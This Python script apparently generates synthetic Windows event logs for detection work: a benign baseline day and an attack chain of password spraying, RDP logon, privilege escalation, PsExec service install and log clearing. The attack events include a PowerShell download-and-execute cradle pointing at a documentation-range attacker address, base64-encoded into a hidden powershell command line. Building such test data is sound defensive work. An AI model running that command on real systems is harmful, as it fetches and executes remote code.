"""Generate synthetic Windows event logs: a benign baseline day and an embedded attack chain.

All IPs are from documentation ranges (RFC 5737). Output is JSON lines, one event per line.
"""
import base64
import datetime as dt
import json
import random
from pathlib import Path

random.seed(42)
DAY = dt.datetime(2026, 11, 20, 0, 0, 0)
USERS = ["jsmith", "mlee", "agarcia", "tnguyen", "rpatel", "kchen", "dbrown", "swilson", "lmartin", "ojones", "hkim", "bdavis"]
HOSTS = ["WS-11", "WS-12", "WS-17", "WS-21", "FS-01", "DC-01"]


def ev(t, **kw):
    return {"TimeCreated": t.strftime("%Y-%m-%dT%H:%M:%SZ"), **kw}


def baseline():
    out = []
    for _ in range(400):
        t = DAY + dt.timedelta(hours=random.uniform(7, 18))
        u = random.choice(USERS)
        out.append(ev(t, EventID=4624, Computer=random.choice(HOSTS), TargetUserName=u, LogonType=random.choice([2, 3, 10]),
                      IpAddress=f"10.0.{random.randint(1, 6)}.{random.randint(10, 200)}"))
    for _ in range(25):  # normal typos, spread out
        t = DAY + dt.timedelta(hours=random.uniform(7, 18))
        out.append(ev(t, EventID=4625, Computer="DC-01", TargetUserName=random.choice(USERS), LogonType=3,
                      IpAddress=f"10.0.{random.randint(1, 6)}.{random.randint(10, 200)}", Status="0xC000006A"))
    for _ in range(30):
        t = DAY + dt.timedelta(hours=random.uniform(8, 17))
        out.append(ev(t, EventID=4688, Computer=random.choice(HOSTS[:4]), SubjectUserName=random.choice(USERS),
                      NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                      CommandLine=random.choice(["powershell.exe Get-ChildItem C:\\Users", "powershell.exe -NoProfile Get-Service",
                                                 "powershell.exe Get-Process | Sort-Object CPU"])))
    out.append(ev(DAY + dt.timedelta(hours=3), EventID=7045, Computer="FS-01", ServiceName="WinDefendUpdate",
                  ImagePath=r"C:\Program Files\Windows Defender\MsMpEng.exe", AccountName="LocalSystem"))
    out.append(ev(DAY + dt.timedelta(hours=10), EventID=4732, Computer="WS-21", TargetUserName="Remote Desktop Users",
                  MemberName="CN=mlee", SubjectUserName="it-admin"))
    return out


def attack():
    out = []
    t = DAY + dt.timedelta(hours=2, minutes=10)
    attacker = "203.0.113.77"
    for i, u in enumerate(USERS):  # password spray: one password, many users
        out.append(ev(t + dt.timedelta(seconds=20 * i), EventID=4625, Computer="DC-01", TargetUserName=u, LogonType=3,
                      IpAddress=attacker, Status="0xC000006A"))
    t += dt.timedelta(minutes=6)
    out.append(ev(t, EventID=4624, Computer="WS-17", TargetUserName="jsmith", LogonType=10, IpAddress=attacker))
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.77/stage2.ps1')"
    enc = base64.b64encode(cradle.encode("utf-16-le")).decode()
    t += dt.timedelta(minutes=3)
    out.append(ev(t, EventID=4688, Computer="WS-17", SubjectUserName="jsmith",
                  NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                  CommandLine=f"powershell.exe -nop -w hidden -enc {enc}"))
    t += dt.timedelta(minutes=8)
    out.append(ev(t, EventID=4732, Computer="WS-17", TargetUserName="Administrators", MemberName="CN=jsmith", SubjectUserName="jsmith"))
    t += dt.timedelta(minutes=12)
    out.append(ev(t, EventID=7045, Computer="FS-01", ServiceName="PSEXESVC", ImagePath=r"%SystemRoot%\PSEXESVC.exe", AccountName="LocalSystem"))
    t += dt.timedelta(minutes=20)
    out.append(ev(t, EventID=1102, Computer="FS-01", SubjectUserName="jsmith"))
    t2 = DAY + dt.timedelta(hours=4)
    for i in range(15):  # separate brute force on one account
        out.append(ev(t2 + dt.timedelta(seconds=8 * i), EventID=4625, Computer="DC-01", TargetUserName="administrator",
                      LogonType=3, IpAddress="198.51.100.9", Status="0xC000006A"))
    return out


if __name__ == "__main__":
    Path("data").mkdir(exist_ok=True)
    base = sorted(baseline(), key=lambda e: e["TimeCreated"])
    full = sorted(base + attack(), key=lambda e: e["TimeCreated"])
    Path("data/baseline_benign.jsonl").write_text("\n".join(json.dumps(e) for e in base) + "\n")
    Path("data/attack_scenario.jsonl").write_text("\n".join(json.dumps(e) for e in full) + "\n")
    print(f"baseline: {len(base)} events, attack scenario: {len(full)} events")
